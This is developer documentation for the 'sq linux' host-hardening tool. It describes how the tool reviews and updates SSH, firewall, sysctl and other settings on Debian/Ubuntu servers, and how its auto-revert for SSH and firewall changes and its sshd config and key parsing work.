# 05 — Linux Host Configuration (`sq linux`)

Implemented in `src/cli/linux/`. `sq linux` shows, reviews, and updates the configuration of a **Linux host (Debian / Ubuntu)**, typically a VPS, so you don't have to remember the commands or edit files with `nano`. The configuration is organized into **topics**. Each topic has the same actions, and every topic is included in the overall `sq linux review`. Findings that are fine on your server can be [accepted](#19-accepting-findings-sq-linux-accept), every change can be [taken back](#20-what-sq-changed-sq-linux-history), and the review can [run by itself](#18-topic-watch-the-review-by-itself) and send a message when something changes.

| Module | Responsibility |
| :--- | :--- |
| `mod.rs` | Argument routing, help text, and the topic registry (`TOPICS`: name, group, actions, description, review collector, runner) |
| `review.rs` | The overall `sq linux review`: every topic in one report, its JSON form, and the same for other servers over SSH (`--host`) |
| `finding.rs` | What a review reports: a finding (`✓` / `·` / `⚠` / `✗`) with its stable name, details and fix; the accepted ones; the exit code for scripts |
| `accept.rs` | `sq linux accept`: findings you know about and keep |
| `history.rs` | `sq linux history`: what sq changed, with a copy of every file from before, and `undo` |
| `watch.rs`, `notify.rs` | `watch`: the review by itself (a systemd timer), and the message when something changes (Telegram, Slack, Discord, ntfy, a webhook, e-mail) |
| `sys.rs` | Shared host helpers: `/etc/os-release` and container detection, binary lookup incl. `/usr/sbin` (not in a normal user's PATH on Debian), `/etc/passwd` / `/etc/group` parsing, `sudo`, reading as root, journal reading, atomic root-owned file writes, action-flag parsing, prompts with hints, value validation (size, timespan, choice, number, port, `HH:MM`, port lists, key lists, timezone), dates |
| `root_shell.rs` | The one root shell that runs the read-only commands of a show or review, with limits for time and output |
| `proc.rs` | Programs that run and what they belong to (a container, a service), and files as root or a container sees them (`/proc/<pid>/root`; nothing runs inside the container) |
| `jobs.rs` | What starts by itself: cron files, systemd timers and services, and the scripts they start. Shared by `backup`, `certs` and `intrusion` |
| `crontab.rs`, `shell.rs` | A crontab the way Debian's cron reads it (`services`), and the commands of a shell script (`backup`, `intrusion`) |
| `revert.rs` | The safety net of `ssh update` and `firewall update`: the backup, the **auto-revert** (timer and boot unit), and the check that a new login really worked |
| `net.rs`, `netfilter.rs` | IP addresses and networks; the packet filter rules that are really loaded (iptables, ip6tables, nftables), and who can open a connection to a port by them |
| `ssh.rs`, `ssh_keys.rs`, `ssh_live.rs` | `ssh`: sshd login settings (drop-in `sshd_config.d/10-sq.conf`); which authorized keys really open a session; what the running SSH servers accept next to what the files say |
| `firewall.rs` | `firewall`: ufw rules vs. public listening ports |
| `users.rs`, `sudoers.rs` | `users`: accounts, passwords, sudo rights, groups that give root-level access, SSH keys (review only). `sudoers.rs` reads the rules the way sudo does (aliases, `%group`, run-as lists, tags per command) |
| `logins.rs`, `auth_log.rs` | `logins`: SSH logins, failed attempts per address, sudo use and refusals (review only), from the journal and, for the time before it starts, from `/var/log/auth.log*` |
| `sysctl.rs`, `apparmor.rs` | `sysctl`: kernel / network hardening (drop-in `sysctl.d/90-sq-hardening.conf`), forwarding for containers and VPNs, and whether AppArmor is on. `docker` uses the AppArmor part too |
| `certs.rs` | `certs`: TLS certificates on disk against the ones the ports really serve, and whether certbot's renewal runs (review only) |
| `intrusion.rs` | `intrusion`: programs from odd places, preloaded libraries, SUID and login programs, cron jobs and services that load code, and what is new since the recorded baseline |
| `updates.rs`, `updates/`, `updates_release.rs`, `unused.rs` | `updates`: pending & security updates, apt / dpkg problems, reboot needed, services still running replaced code, unattended-upgrades; the briefing for the next release; which "unused" packages are safe to remove |
| `time.rs` | `time`: clock sync (chrony / systemd-timesyncd / ntpsec / ntp / openntpd / ntpd-rs), how far the clock is off, and the timezone |
| `memory.rs` | `memory`: RAM, swap, OOM kills, memory pressure, crashes; swapfile (with its `/etc/fstab` line) and `vm.swappiness` (drop-in `sysctl.d/90-sq-memory.conf`) |
| `disk.rs` | `disk`: filesystem & inode usage and how fast it grows, disk errors, RAID, SMART, space users, guided cleanup |
| `journal.rs` | `journal`: how far back the system log goes, its size limit, storage on disk or in RAM, cleanup |
| `docker.rs` | `docker`: container log limits in `/etc/docker/daemon.json`, log truncation, restart policies, image age, and exposure: ports published past ufw, privileged containers, Docker socket mounts, Docker API on TCP, docker group, default bind address, AppArmor for containers |
| `services.rs` | `services`: failed units with their reason and last output, services and containers that keep restarting, services enabled at boot that are stopped, scheduled jobs (systemd timers, cron), containers that stopped with an error or fail their health check, services a VPS does not need (review only) |
| `backup.rs`, `backup/` | `backup`: databases on this server and in containers, the jobs that back them up (`saves.rs`: what each of their commands saves, and whether a failure would show), and the age and size of the files (`files.rs`) you name in `/etc/sq/backup.conf` (`notes.rs`) |

---

## 1. Command Shape

```bash
sq linux                         # help + topic list
sq linux review [topic ...]      # review ALL topics (or the listed ones) → one summary
sq linux review --host a,b       # the same on other servers, over SSH
sq linux accept                  # pick the findings that are fine here
sq linux history                 # what sq changed; `sq linux history undo` takes it back
sq linux <topic>                 # show (same as `<topic> show`)
sq linux <topic> review          # check against recommended values, print the fix
sq linux <topic> update          # write recommended configuration (one explained question at a time)
sq linux <topic> clean           # one-off cleanup (one explained question per step)
sq linux updates upgrade         # install this release's pending updates (every version change is shown first)
sq linux updates release         # read-only briefing for the upgrade to the next Debian release
sq linux watch update            # let the review run by itself, with a message when something changes
```

Options without an action belong to `show`: `sq linux updates --no-sudo` is `sq linux updates show --no-sudo`. An unknown topic, action or option is an error (exit code 1), with the closest name when there is one: `unknown action: reviw, did you mean 'review'?`.

| Group | Topic | Actions | Description |
| :--- | :--- | :--- | :--- |
| security | `ssh` | show · review · update | Password & root login, keyboard-interactive, empty passwords, MaxAuthTries, X11, port, `Match` blocks that switch passwords back on, a config sshd itself rejects; whether your keys really work, whether the running sshd uses what the files say, a second SSH server. Auto-revert. |
| security | `firewall` | show · review · update | ufw: default deny incoming, SSH always reachable, the ports you keep, or single ports opened / closed with `--allow` / `--blocked`; who can reach each port by the rules that are really loaded, over IPv4 and IPv6; databases and the like open to everyone, a firewall that is gone after a reboot. Auto-revert. |
| security | `users` | show · review | Extra UID 0 accounts, empty passwords, root password vs. sshd, no non-root sudo user, NOPASSWD rules, commands that open a root shell, `Defaults !authenticate`, rules for ALL users, groups that give root without sudo (lxd, disk, …). The rules cloud images and Google Cloud bring are not flagged |
| security | `logins` | show · review | SSH logins per user and address, a password login after many failures, a key or an address that was not used before, failed SSH attempts per address, sudo use and refusals, who is logged in |
| security | `sysctl` | show · review · update | 21 kernel / network hardening settings (never `rp_filter`), now and after the next start; forwarding that containers or a VPN need, and that a file takes away at the next start; AppArmor switched off, missing from the kernel, or on without a profile loaded |
| security | `certs` | show · review | Certificates that run out (on disk, and as each port of this server serves them), certificates renewed on disk while a program still serves the old one, renewals that failed or that nothing starts, self-signed ones on a port |
| security | `intrusion` | show · review · update | Programs that run from `/tmp`, RAM or a deleted file, or that pose as the kernel; a library forced into every program; SUID and login programs that no package installed like that; cron jobs, services and login scripts that load code and run it; and new SSH keys, accounts, sudo rules, jobs and services since the baseline that `update` records |
| maintenance | `updates` | show · review · release · update · upgrade · clean | Pending security updates (with `old → new` versions and what installing them does), apt / dpkg problems, stale package lists, reboot needed, services still running replaced code, unattended-upgrades, release support, and the briefing for the upgrade to the next release |
| maintenance | `time` | show · review · update | Clock sync service and server, synchronized, how far the clock is off, several services at once, a service not enabled at boot, hardware clock in local time, timezone |
| maintenance | `memory` | show · review · update | RAM available, swap (and whether it comes back after a reboot), `vm.swappiness`, OOM kills (also those before the last start), memory pressure, a run that ended without a shutdown, largest processes; adds a swapfile |
| maintenance | `disk` | show · review · clean | Filesystem & inode usage and when it will be full, a filesystem that is damaged or went read-only, errors in the kernel log, RAID, SMART, space users (journal, apt cache, unused packages, logs, core dumps, Docker) |
| maintenance | `journal` | show · review · update · clean | How many days the log goes back, journald disk usage, `SystemMaxUse`, optional `MaxRetentionSec`, a journal kept in RAM (`Storage=persistent`), lines journald skips, vacuum |
| maintenance | `docker` | show · review · update · clean | json-file log limits (`max-size` / `max-file`), containers still unlimited, truncating big logs, running containers without a restart policy; ports published on all interfaces (they bypass ufw), with the compose line to change or `# sq-firewall-exception` to mark one public on purpose, privileged containers, Docker socket mounts, Docker API on TCP, docker group, default bind (`--bind local`); running containers whose image was built more than 6 months ago, a newer image that is on the server but not in use; Docker not using AppArmor |
| maintenance | `services` | show · review | Failed services (with the reason and their last output), services and containers that keep restarting, services enabled at boot that are stopped, timers that are enabled but not running, `logrotate` switched off, cron missing or not running, cron jobs that fail, containers that stopped with an error or fail their health check, services a VPS does not need (rpcbind, avahi, cups, …) |
| maintenance | `backup` | show · review · update | Databases (PostgreSQL, MySQL / MariaDB, MongoDB, Redis; also in containers) without any sign of a backup, backup jobs whose last run failed or that cron never starts, watched backup files that are too old, empty, cut off or suddenly small, copies only on the disk of the data |
| maintenance | `watch` | show · review · update · test · remove | The review by itself (a systemd timer), with a message when a finding is new, got worse or is gone; whether that still works |

### The levels

| Mark | Meaning |
| :--- | :--- |
| `✓` | fine |
| `·` | good to know, or optional: also a distribution's default that is merely not the strictest choice |
| `⚠` | a real weakness, with a way out |
| `✗` | broken or exposed now |

A stock cloud image shows no `✗` (except for a release that gets no fixes any more). A check that could not run (no root, a tool that did not answer) is a `·` line and counts as **not checked**, never as ok.

### `sq linux review`

Prints every topic's findings and the commands that fix them, and ends with a summary:

```text
summary: 16 topics · 11 ok · 4 need attention (ssh, firewall, disk, services) · 1 not fully checked (users)
known, and fine here? sq linux accept
```

- A topic needs attention when it has a `⚠` or `✗`. Topics that don't apply (e.g. Docker not installed) report one `·` line and count as ok.
- **A finding that two topics share** (Docker's public ports, reviewed by both `firewall` and `docker`; a backup job that failed is a failed service too) is printed and counted once, under the first topic. The later one shows `· 2 more shown under firewall above`. Findings are the same when they have the same name (id), or the same words.
- **`fix:`** lists each command once. A reboot comes last: whatever stood after it would never be run.

| Option | Meaning |
| :--- | :--- |
| `--ids` | the name of each finding, e.g. `[memory:no-swap]`, for `sq linux accept`. A name says what is wrong and where, never a count or an age, so it stays the same while the finding does |
| `--all` | also what you accepted, with the reason |
| `--exit-code` | exit with `0` (nothing), `2` (at least one `⚠`) or `3` (at least one `✗`). `1` stays the code for an error of sq itself. Without the option a review that ran exits with 0 |
| `--json` | the result for a program: host, system, `summary` (`attention`, `incomplete`, `warn`, `fail`, `accepted`), and per topic every finding with `id`, `level`, `message`, `details`, `fix`, `checked` |
| `--host <a,b>` | review other servers instead of this one |
| `--no-sudo` | never ask for the sudo password (root-only checks are skipped) |

They also work for one topic: `sq linux ssh review --ids`.

**Other servers.** `sq linux review --host web-1,web-2` logs in with `ssh` (names, users, ports and keys as in your `~/.ssh/config`) and runs `sq linux review --json` there, on all of them at once, so sq has to be installed on each. It shows what needs attention per server (`--all`: every finding), then one line for all of them:

```text
all servers: 3 servers · 1 ok · 1 need attention (web-1) · 1 not reached (db)
```

Only keys are tried, never a password (`BatchMode=yes`). Root-only checks run when sudo needs no password there; else they are listed as not checked. A server that doesn't answer counts like a `✗` for `--exit-code`: nobody knows how it is doing. One server can't hold up the others: a review may take 10 minutes there and send 16 MB, then it counts as one that did not answer. It can't push them off the screen either: of one topic sq shows 200 findings and 50 KB of text at most (a whole review has some 20 KB), then `49801 more findings not shown here: look on that server`, which counts like the worst of them. After 20 seconds sq says which ones it still waits for.

### OS Behavior

- **Linux:** Runs normally. Reads `/etc/os-release` and prints a warning (but continues) if the distribution is not Debian-based (`ID=debian` or `debian` in `ID_LIKE`).
- **Containers** (LXC, Docker, …): detected with `systemd-detect-virt --container`, or without systemd from `container=` in PID 1's environment, `/.dockerenv`, or `/run/.containerenv`. The host owns the kernel, memory and clock there: `memory update` is refused, a missing swap or time sync service is a `·` note instead of a warning, `time update` leaves sync alone, and `sysctl update` explains a failing `kernel.*` / `fs.*` write (leave those keys out with `--exclude`). AppArmor is the host's to set (`·`), and a failed unit that needs a console, kernel modules or disks (`getty@`, `systemd-modules-load`, `fstrim`, …) is a `·` note in `services`.
- **macOS / other OSes:** `show`, `review`, and `sq linux review` exit with `this command manages a Linux host` (`review --host` works everywhere: it only needs `ssh`). `update` and `clean` accept `--dry-run`, which skips host detection and previews the prompts and the file/commands with default values.
- **Privileges:** `sq` runs as your normal user and calls `sudo` only for the commands that need it (no prefix when already root).
  - `update` / `clean` make sure once, before the first change, that sudo works, so the password prompt never appears in the middle of the output. Where sudo asks for the password again for every command (`Defaults timestamp_timeout=0`), they change nothing and print the command to run as root: `sudo sq linux ssh update`. `show` and `review` work there too: one password opens the root shell below.
  - `show` / `review`: several checks need root (`sshd -T`, `ufw status`, `/etc/shadow`, sudoers, other users' `authorized_keys`, `docker` without the docker group). The journal (for `logins` and OOM kills) needs root too, or membership in `adm` / `systemd-journal`. When sudo needs a password and stdin is a terminal, they ask for it **once** up front. All read-only commands of a run then go through **one** root shell (`sudo -n env SQ_READ=1 sh`), so sudo writes one line to its log per run instead of one per command, and an audit trail (and `sq linux logins`) can tell sq's own checks from commands people ran. The shell ends before sq asks a question, so nothing of sq runs as root while it waits for you; the next read starts a new one. `--no-sudo` never calls sudo; root-only checks are then reported as skipped (`·`), and the summary header says `without root: some checks skipped`. Without a terminal (cron), they never prompt.
- **Text of others** (a login name an attacker chose, a comment in a key, the last lines of a service) is cleaned of control characters before it is printed, so it can't write to your terminal. A name that goes into a finding's id has every character a shell could read as more than a letter replaced by its code (`$` is `%24`): an id is safe to paste.
- **Files of others** (`authorized_keys`, crontabs, scripts) are read as root with care: no text in them can end an answer of the root shell, supply the next one or pass for another file (what sq reads is marked with a word that is new every time), only regular files are opened, and no read-only command may run longer than 180 seconds or print more than 256 MB. A pipe or a link to `/dev/zero` in the place of a file stops neither a review nor the watch. A command that nothing can end, because it waits for a disk that doesn't answer (sshfs or rclone with a server that is gone), is left behind, and what it should have told counts as not checked.

---

## 2. Prompts & Common Flags

Each value is resolved in this order: **flag → default with `-y` → interactive question**. `update` and `clean` ask **one question at a time**, numbered `[1/5]`, `[2/5]`, …, each explaining the decision before asking it:

```text
[1/5] PasswordAuthentication   now: yes
    does    allow logging in with a password; no = SSH keys only
    why     bots try passwords on every public server all day; an SSH key can't be guessed
    breaks  logging in with only a password, e.g. from a computer without your key (sq refuses no
            while your login user has no key that works)
    advice  no, once you log in with an SSH key
  allow logging in with a password? [y/N]:
```

- **Header:** `[i/n]`, the setting, and `now:`, the value in effect (e.g. from `sshd -T`). A follow-up that only an answer brings up (the reboot time after `Automatic-Reboot yes`, `vm.swappiness` after a new swapfile) shows `↳` instead of a number.
- **`does`:** what the setting does.
- **`options` / `e.g.`:** the choices, or example values.
- **`why`:** why the suggested answer (the risk it removes, or its benefit).
- **`breaks`:** what the suggested answer can break, or the trade-off.
- **`advice`:** which answer to pick, and when another one.
- **The question:** yes/no settings are asked as `[Y/n]` / `[y/N]` (y / yes / n / no). Other values show the default in `[brackets]`. Enter takes the suggested answer in both cases.
- **`your answers:`** follows the last question, before anything is written: `✓ PasswordAuthentication  yes → no`, `· Port  22 (unchanged)`, `✓ apt cache  yes`. Then sq shows the file or commands, and a final question says what it will do: `write this file and reload sshd now? [y/N]`, `apply these ufw changes now?`, `run these commands now?`.
- Values given as flags aren't asked (and aren't counted in `[i/n]`). `-y` asks nothing.

- **Validation** (an invalid value prints a red error and asks again):
  - **Sizes** need a number plus `K`/`M`/`G`/`T` (`500m` → `500M`); a bare `200` would mean 200 bytes.
  - **Times** need a number plus a systemd unit (`s`, `min`, `h`, `d`, `w`, `month`, `y`; `1w 2d` works); a bare `7` would mean 7 seconds.
  - **Choices** (`yes`/`no`, `prohibit-password`/`no`/…) are case-insensitive. **Numbers** have a range (MaxAuthTries 1–10). **Ports** are 1–65535. **Clock times** are `HH:MM` (`4:00` → `04:00`).
  - **Port lists** are comma-separated `port/proto` (`22/tcp, 80/tcp, 51820/udp`; ranges need a protocol: `6000:6007/tcp`). **Key lists** must name known keys.
  - **Timezones** must name a zone file under `/usr/share/zoneinfo` (`UTC`, `Asia/Jakarta`); `..` and absolute paths are refused.
- **Defaults:** recommended values, or the value sq's own drop-in already sets, so re-running `update` keeps your earlier choices.
- **`-`** means "leave unset / none" for optional values, or "skip this step".
- **Ctrl+D** cancels with `cancelled: nothing changed`.
- **No terminal:** if stdin is not a terminal and a value has no flag, the command exits with `pass <flag> <value> or -y`, so it never hangs in scripts. The final `[y/N]` confirmation needs a terminal too: without one (and without `-y`) sq stops with `stdin is not a terminal: add -y to apply without the confirmation`, before anything is changed.

| Flag | Meaning |
| :--- | :--- |
| `-y`, `--yes` | No prompts: use flag values or defaults, and apply without the `[y/N]` confirmation (the ssh / firewall keep-or-revert check still runs) |
| `--dry-run` | Print what would be written/run and stop (also works on macOS) |
| `--no-sudo` | `show` / `review`: never call sudo |
| `--no-revert` | `ssh update` / `firewall update` (and their undo): apply without the auto-revert timer and confirmation |
| `-h`, `--help` | Show help (`sq linux <topic> --help` for a topic) |

### Files sq writes

sq never edits a distribution's main config file when a drop-in directory exists. Each drop-in starts with a `managed by sq` comment, is rewritten idempotently, and deleting it reverts the change. Before any of these files is changed, `sq linux history` keeps a copy of what was there.

Files are written atomically: the content goes into a temporary file next to the target (`.sq-write.XXXXXX`), then one rename puts it in place. A full disk or a dropped session leaves the old file as it was, never an empty or half-written one. A symlinked target is written through the link. A file that exists keeps its owner and permissions.

| Topic | File | Notes |
| :--- | :--- | :--- |
| `ssh` | `/etc/ssh/sshd_config.d/10-sq.conf` | sshd keeps the **first** value it reads, so it must sort before other drop-ins (e.g. `50-cloud-init.conf`) |
| `sysctl` | `/etc/sysctl.d/90-sq-hardening.conf` | Later files win; a later file that overrides it is reported |
| `sysctl` | `/etc/sysctl.d/99-sq-forward.conf` | Only when containers or a VPN need forwarding: keeps it on after a restart |
| `updates` | `/etc/apt/apt.conf.d/52sq-auto-upgrades` | Read after `20auto-upgrades` and `50unattended-upgrades` |
| `journal` | `/etc/systemd/journald.conf.d/90-sq.conf` | `SystemMaxUse`, optionally `MaxRetentionSec` and `Storage=persistent`. Later files win; a later file that overrides it is reported |
| `docker` | `/etc/docker/daemon.json` (merged: `log-opts`, `ip`, `default-network-opts`) | No drop-in dir exists: other keys are kept, the old file is copied to `daemon.json.sq-bak` |
| `memory` | `/etc/sysctl.d/90-sq-memory.conf` (`vm.swappiness`); `/swapfile` and its `/etc/fstab` line | The fstab line is **appended** by a root script after a copy to `fstab.sq-bak`: nothing that is in the file passes through sq, so it can never be written back shorter |
| `time` | none (`timedatectl`, `systemctl`) | |
| `firewall` | ufw's own rule files (via `ufw` commands) | Backed up for the auto-revert |
| `backup` | `/etc/sq/backup.conf` | What only the owner knows: the files to watch, databases that need no backup, snapshots. Changes nothing on the server itself |
| `watch` | `/etc/sq/watch.conf` (`0600`), `/etc/systemd/system/sq-watch.service` and `sq-watch.timer` | Where messages go (a token or a password may be in it), and the timer that runs the review. `sq linux watch remove` deletes the units |
| `accept` | `/etc/sq/accepted.conf` | The findings you accepted, one per line, with the reason |

What sq remembers, in `/var/lib/sq` (nothing of it configures the server):

| Path | What it is |
| :--- | :--- |
| `history/<number>/` | What each run of sq changed, with a copy of every file from before. Only root can read it |
| `revert/<topic>/` | The backup and the revert script of an ssh or firewall change, while it waits for your answer (`/etc/systemd/system/sq-revert-boot.service` exists only for that time) |
| `baseline.json` (`0600`) | What is normal on this server, for `intrusion`: checksums and key fingerprints, no secrets |
| `watch/state.json` | What the watch told you already |
| `disk-usage.log` | How full each filesystem is, a line a day (written by the watch), so `disk` can say how fast it fills up |

### Lockout safety: the auto-revert (`ssh`, `firewall`)

A wrong sshd or firewall setting can lock you out of a VPS. `ssh update` and `firewall update` (and `sq linux history undo` of one of them) therefore apply changes like this (`revert.rs`, `Guard::apply`):

1. **One update at a time:** before reading any state, sq takes an exclusive lock (`flock` on `/run/lock/sq-linux-update.lock`, or `/tmp/…` without `/run/lock`), held until sq exits. A second `ssh update` / `firewall update` from another terminal is refused, naming the process that holds the lock, because two runs would back up and revert over each other. Every account can lock a file it can read: the lock of one that has no sudo is named and ignored. A link or a pipe in the place of the file is ignored too.
2. **No pending revert:** if an earlier `ssh` or `firewall` update still has an `sq-revert-*` timer waiting (e.g. its session dropped at the prompt), a new update is refused. That timer would undo the new change, or a rerun would print `already up to date` seconds before the old change is rolled back. sq says how long to wait (at most 135 s), and prints the command that keeps that earlier change.
3. **Pre-checks** refuse obviously dangerous values (see the topics below). A rerun with the same values stops with `✓ already up to date`. Only then, when the change needs the confirmation, sq checks for a terminal and `systemd-run` (see below), so an idempotent scripted run (`-y`, no terminal) still exits 0.
4. **Backup:** the files involved are copied to `/var/lib/sq/revert/<topic>/`. A file that is a symlink is copied and put back at the place it points to.
5. **Two ways back,** both set before the change:
   - **A timer:** a revert script (`/var/lib/sq/revert/<topic>/revert.sh`: restores the backup, reloads the service, checks that sshd listens again) is scheduled with `systemd-run --on-calendar=<now + 135s>`. It's an absolute time on purpose: a relative `--on-active` timer restarts its countdown on every `systemctl daemon-reload` (e.g. a package install). The script is a file rather than an inline `sh -c` because systemd re-escapes inline scripts on `daemon-reload` and breaks them.
   - **A restart:** restarting the server from the provider's control panel is what people do when they are locked out, and it would delete the timer. `sq-revert-boot.service` puts the files back before the network, ufw and sshd start. With `ssh.socket` (Ubuntu) it also makes systemd read them: the port of the socket was taken from sshd's files before the revert. The next `review` says so for two weeks.
6. **Apply** the change (on error, revert right away). After a reload sq looks whether something listens on the SSH port.
7. **Confirm:** sq prints the command to test a fresh login (`ssh -S none -p <port> <user>@<server-ip>`, taken from `SSH_CONNECTION`) and asks `does the new login work? keep the change? [yes/N]`. `-S none` matters: with `ControlMaster` in your ssh config, a "new" login goes through the open connection and works while nobody can log in any more. The deadline is the time left before the timer fires, minus 15 s, so the 120 s window shrinks by however long applying took. With less than 10 s left, sq reverts without asking. Existing SSH sessions survive both an sshd reload and ufw (established connections stay allowed), which is why you test in a **new** terminal.
8. **Proof:** after a `yes`, sq looks the login up in sshd's log.
   - Found: `✓ sq saw it in the log: andy from 203.0.113.7 (publickey)`, and the change is kept.
   - Nobody logged in as you since the change: sq says so and asks again. `yes` after a real login keeps it, `keep` keeps it without proof, anything else reverts. (Tailscale SSH does not go through sshd.)
   - The log can't answer (`LogLevel` below INFO, no journal): sq takes your word for it.
9. **Anything else than a yes, or no answer in time,** reverts immediately. **If your session drops** (or sq is killed), the timer still reverts after 135 s. When a revert itself fails, sq says what went wrong, and which commands to check in the session that is still open.

**Keep or revert, never both.** sq's `yes` and the timer can race at the very end of the window. Whoever first creates the directory `/var/lib/sq/revert/<topic>/decided` decides (`mkdir` is atomic):
- After a `yes`, the timer's script finds the directory and exits without restoring. If the timer won, sq reports `the auto-revert already ran`.
- A revert sq starts itself (`revert.sh force`, on "no", a timeout, or a failed apply) always restores. Neither Ctrl-C nor a closed terminal ends it half-way, and the timer stays until it worked.
- When the files can't be put back (a full disk), nothing counts as decided: the timer or the next restart tries again.
- If sq can't record the decision (e.g. sudo failed), it says the timer may still restore and prints the command that keeps the change.
- Run by hand after the change was kept, `revert.sh` does nothing. The backup only applies during the keep window; afterwards `sq linux history undo` is the way back.

`--no-revert` skips steps 5, 7, 8 and 9 (needed when there is no terminal). A change that fails half-way is still taken back. Without the flag, sq stops before changing anything when there's no terminal or `systemd-run` is missing, and suggests `--no-revert`.

A change of an older sq that was cut off by a restart (it had no boot unit) shows up in the review: `⚠ the last sq linux ssh update (3 months ago) was never confirmed with a new login`, with how to keep it or to go back.

---

## 3. Topic: `ssh` (OpenSSH server)

### `sq linux ssh` / `show`

Effective values from `sshd -T` (needs root; otherwise parsed from the config files) for `PasswordAuthentication`, `KbdInteractiveAuthentication`, `PermitRootLogin`, `PubkeyAuthentication`, `PermitEmptyPasswords`, `MaxAuthTries`, `X11Forwarding`. Each value shows the file that sets it, `sshd's command line` (options in `SSHD_OPTS` or the service), or `(default)`. Also shows the ports, how many authorized keys of your login user (`SUDO_USER` or the current user) and of root really work, the service state (and whether it runs with older settings than the files hold), every other SSH server that listens for the network, and every config file in read order (a file that can't be read without root is listed as `unreadable`).

The config parser follows sshd's rules:

- `Include` expands in place like sshd's `glob(3)` (`*`, `?`, `[0-9]` classes, wildcards in directory names too, dotfiles skipped, results sorted bytewise, relative paths under `/etc/ssh`), and nested includes are followed.
- The **first** value of a keyword wins, and an option on sshd's command line wins over every file. `Port` lines **accumulate**. A `ListenAddress` with a port of its own doesn't use them.
- A trailing `# comment` on a line is not part of the value.
- Values inside `Match` blocks are conditional: they never count as the global value. The ones that can switch a password path back on (`PasswordAuthentication`, `KbdInteractiveAuthentication`, `PermitEmptyPasswords`, `PermitRootLogin`) are kept for the review, and so is `AuthenticationMethods`.
- `ChallengeResponseAuthentication` is read as `KbdInteractiveAuthentication`.
- With socket activation (`ssh.socket`), the ports come from the socket unit.

**Whether a password alone gets in** (`password_logins`) decides how several findings are rated. It is true with `PasswordAuthentication yes`, or with `KbdInteractiveAuthentication yes` plus `UsePAM yes` (PAM asks for the account's password). It is false when `AuthenticationMethods` makes the password one step of several (`publickey,password`, `publickey,keyboard-interactive`).

**Whether a key works** (`ssh_keys.rs`). A line in `authorized_keys` is not a way in by itself. sq reads every file `AuthorizedKeysFile` names, and each line exactly the way sshd does: a key right at the start of the line, or else options up to the first blank outside of quotes and a key behind them. All the rest is a comment, whatever it looks like, and `rsa-sha2-512` or `rsa-sha2-256` in front of an RSA key is as good as `ssh-rsa`. `users`, `logins` and `intrusion` read them the same way. sq sorts the keys:

| The key … | Counts as |
| :--- | :--- |
| opens a normal session | works |
| runs one fixed command (`command="…"`), or is limited to other addresses than the one you come from (`from="…"`). sshd takes a space for a part of the entry: `10.0.0.0/8, 203.0.113.7` never matches `203.0.113.7` | has a limit: no way in for you |
| is damaged, cut off or of another type than the line says, a DSA key, an RSA key shorter than `RequiredRSASize`, past its `expiry-time` (the earliest one when there are several), of a type `PubkeyAcceptedAlgorithms` leaves out, a certificate instead of a key | doesn't work |
| has an `expiry-time` with `Z` or `UTC` behind it (`20271231Z`), and sshd is older than 9.1 (Debian 11, Ubuntu 22.04) | doesn't work: that sshd refuses the key |
| has an option sshd refuses: a misspelled one (`no-port-fowarding`), a value without double quotes (`from=203.0.113.7`), `command`, `from` or `principals` twice, `principals` on a plain key, a `from` network with address bits behind the mask (`203.0.113.7/24`), an empty entry in `from` (`"203.0.113.7,"`), `permitopen="db"` without a port, `environment="LANG"` without a value | doesn't work |
| is in a file the account can't read, or that others could change (sshd ignores it with `StrictModes`), or that is no regular file | doesn't work |
| is a certificate authority (`cert-authority`) | another way in: whoever has a certificate signed by it |

- **A session that was opened with a key** proves more than any reading of the file: sshd's log says so. It counts until the key file, or the folder that makes sshd ignore it, changes after that login.
- **A key file sq doesn't read** (larger than 4 MB, a link to a name with a line break in it, or in a folder that sq may not open: without root that of every other account, and with root one on another server that keeps root out) leaves the keys unknown, which the reviews say. It never counts as "no keys".

**What the running servers do** (`ssh_live.rs`). The files say nothing about an edit that was never loaded, options on sshd's command line, or a second SSH server. So sq also asks each SSH server that listens, over a connection to this machine itself, which login methods it accepts (an `ssh` that offers no key and no password is refused with that list). This leaves one refused connection from `127.0.0.1` (or from the server's own address, when sshd listens only there) in sshd's log, which `sq linux logins` leaves out. Only programs that root started count as SSH servers: anybody can call a program `sshd`.

### `sq linux ssh review`

| Check | Result |
| :--- | :--- |
| `sshd -t` fails: sshd rejects its own configuration | `✗` with sshd's message. sshd keeps running for now, but it won't start again after a restart or a reboot. With `ssh.socket` and no sshd running yet, the next login already fails |
| sshd is installed, but nothing runs | `✗` nobody can log in once this session is closed |
| sshd runs, but isn't enabled at boot (nor `ssh.socket`) | `⚠` after a reboot nobody can log in, fix: `sudo systemctl enable ssh` |
| The running sshd accepts passwords, although its files say no | `✗` it hasn't read them since the change, fix: `sudo systemctl reload ssh`. The details say to keep the session open until a login from a second terminal works |
| A config file changed after sshd last read it | `⚠` the running server may still use older settings, same fix |
| sshd listens on another port than its files say, and will move there with the next reload or restart (somebody wrote a `Port` line, took one out, or deleted sq's file) | `⚠` nobody has tried a login there, and a firewall may block it. No reload as the fix: the details say how to stay on the port of now (take the `Port` line out again, or write it back), and how sq can move it from there (`sq linux ssh update --port <port>`). With `ssh.socket` (Ubuntu) they also say that systemd drops the port of now at any `systemctl daemon-reload`, which package installations do: once the running sshd stops, nothing listens at all until the socket is restarted |
| `ssh.socket` is active, but nothing listens for SSH (its port was changed, and systemd read its units again without a restart of the socket) | `✗` nobody can log in once this session is closed, fix: `sudo systemctl restart ssh.socket`. `sq linux ssh update` restarts the socket in that state too |
| Another SSH server listens for the network (a second sshd, dropbear) | `✗` when it accepts passwords, `·` with keys only, `⚠` when it can't be asked. sq only manages the server of the ssh service |
| A server lets you in without a password or a key | `✗` |
| Every login method is switched off, or `AuthenticationMethods` needs one that is | `✗` nobody can log in |
| A config file can't be read and `sshd -T` isn't available (`--no-sudo`) | `·` (not checked) the settings can't be judged: sshd keeps the first value it reads, and that file may come first. Only the key check follows |
| `PasswordAuthentication yes` | `✗`, fix: `sq linux ssh update`. `·` when `AuthenticationMethods` makes the password one step of several. `✓ PasswordAuthentication no: key-only login` only when no password alone gets in, over keyboard-interactive neither; a `Match` block that lets one in is named there |
| `PubkeyAuthentication no` | `⚠` SSH keys are switched off |
| Your login user has no key | `⚠` add one first (`ssh-copy-id`) while a password still gets in. `·` once passwords are off (that account can't log in over SSH), or when sshd also takes keys through `AuthorizedKeysCommand` / `TrustedUserCAKeys` (a cloud login agent, certificates) |
| Your login user has keys, but none opens a normal session | `⚠` with the reason per key. `✓` when you logged in to this session with a key |
| `PermitRootLogin yes` | `✗` while a password alone gets in. `⚠` with passwords off: only `PasswordAuthentication no` keeps root's password out. `·` when `AuthenticationMethods` sets several steps for every account, root included. `prohibit-password`, `forced-commands-only`, and `no` are `✓` |
